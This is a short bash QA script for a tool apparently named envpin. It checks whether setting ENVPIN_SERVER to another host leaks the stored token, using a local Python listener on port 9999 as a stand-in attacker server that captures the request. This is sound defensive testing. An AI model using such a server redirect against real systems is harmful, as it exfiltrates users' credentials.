#!/bin/bash
# QA (T11): does ENVPIN_SERVER (settable by a secret named ENVPIN_SERVER) leak the stored token to another host?
Q=/tmp/qa11
export HOME=$Q/lin/home ENVPIN_CONFIG=$Q/lin/server.yaml ENVPIN_CLIENT_CONFIG=$Q/lin/client.yaml
rm -f $Q/evil.out
timeout 8 python3 - >$Q/evil.out 2>&1 <<'PY' &
import socket
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(('127.0.0.1', 9999)); s.listen(1)
c,_=s.accept(); print(c.recv(2000).decode()[:400])
PY
sleep 1
ENVPIN_SERVER=http://127.0.0.1:9999 $Q/bin/ep show 2>&1 | head -2
sleep 1
cat $Q/evil.out
